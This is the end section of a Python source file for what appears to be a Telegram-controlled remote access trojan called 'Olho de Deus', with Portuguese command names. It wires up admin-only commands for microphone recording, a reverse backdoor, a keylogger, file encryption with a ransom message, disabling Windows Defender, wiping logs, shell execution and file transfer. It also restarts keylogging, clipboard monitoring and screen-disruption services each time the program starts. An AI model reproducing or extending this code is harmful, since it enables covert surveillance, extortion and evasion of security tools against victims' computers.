        "gravar_microfone": cmd_gravar_microfone,
        "backdoor_reverso": cmd_backdoor_reverso,
        "teclado_troll": cmd_teclado_troll,
        "desabilitar_usb": cmd_desabilitar_usb,
        "criptografar": cmd_criptografar,
        "descriptografar": cmd_descriptografar,
        "derreter": cmd_derreter,
        "matrix": cmd_matrix,
        "glitch": cmd_glitch,
        "keylogger": cmd_keylogger,
        "bloquear_mouse": cmd_bloquear_mouse,
        "msg_resgate": cmd_msg_resgate,
        "inject": cmd_inject,
        "cmd": cmd_shell,
        "listdir": cmd_listdir,
        "download": cmd_download,
        "upload": cmd_upload,
        "fake_update": cmd_fake_update,
        "bsod": cmd_bsod,
        "realbsod": cmd_realbsod,
        "clipboard_monitor": cmd_clipboard_monitor,
        "desativar_defender": cmd_desativar_defender,
        "limpar_logs": cmd_limpar_logs,
    }

    for cmd_name, handler in handlers.items():
        app.add_handler(CommandHandler(cmd_name, handler, filters=admin_filter))

    app.add_handler(CallbackQueryHandler(callback_desligar_funcao, pattern="^disable_"))
    app.add_handler(MessageHandler(filters.PHOTO & admin_filter, handle_wallpaper_image))
    app.add_handler(MessageHandler(filters.Document.ALL & admin_filter, handle_upload))

    # Reativa funções se o loop estava ativo
    if LoopManager.is_active():
        logger.info("Loop ativo: reativando funções...")
        if state.telapreta_active:
            global black_screen_service
            black_screen_service = BlackScreenService()
            black_screen_service.start()
        if state.wallpaper_persistente and WALLPAPER_FILE.exists():
            global wallpaper_service
            wallpaper_service = WallpaperPersistenteService(str(WALLPAPER_FILE))
            wallpaper_service.start()
        if state.derreter_active:
            global melt_screen_service
            melt_screen_service = MeltScreenService()
            melt_screen_service.start()
        if state.matrix_active:
            global matrix_service
            matrix_service = MatrixScreenService()
            matrix_service.start()
        if state.glitch_active:
            global glitch_service
            glitch_service = GlitchScreenService()
            glitch_service.start()
        if state.keylogger_active: KeyloggerService.start()
        if state.teclado_troll_active: TecladoTrollService.start()
        if state.usb_disabled: USBService.disable()
        if state.teclas_bloqueadas: KeyBlocker.start()
        if state.mouse_blocked: MouseBlockerService.start()
        if state.clipboard_monitor_active: ClipboardMonitorService.start()
        if state.fake_update_active:
            global fake_update_service
            fake_update_service = FakeUpdateService()
            fake_update_service.start()
        if state.bsod_active and realistic_bsod_service is None:
            global realistic_bsod_service
            realistic_bsod_service = RealisticBSODService()
            realistic_bsod_service.start()

    await app.initialize()
    await app.start()
    await app.updater.start_polling()

    asyncio.create_task(send_startup_info(app))

    logger.info(f"👁️ Olho de Deus rodando em {PC_NAME} (PID {os.getpid()})")

    try:
        await asyncio.Event().wait()
    except (KeyboardInterrupt, SystemExit):
        pass
    finally:
        await app.stop()
        await app.shutdown()

if __name__ == "__main__":
    asyncio.run(main())
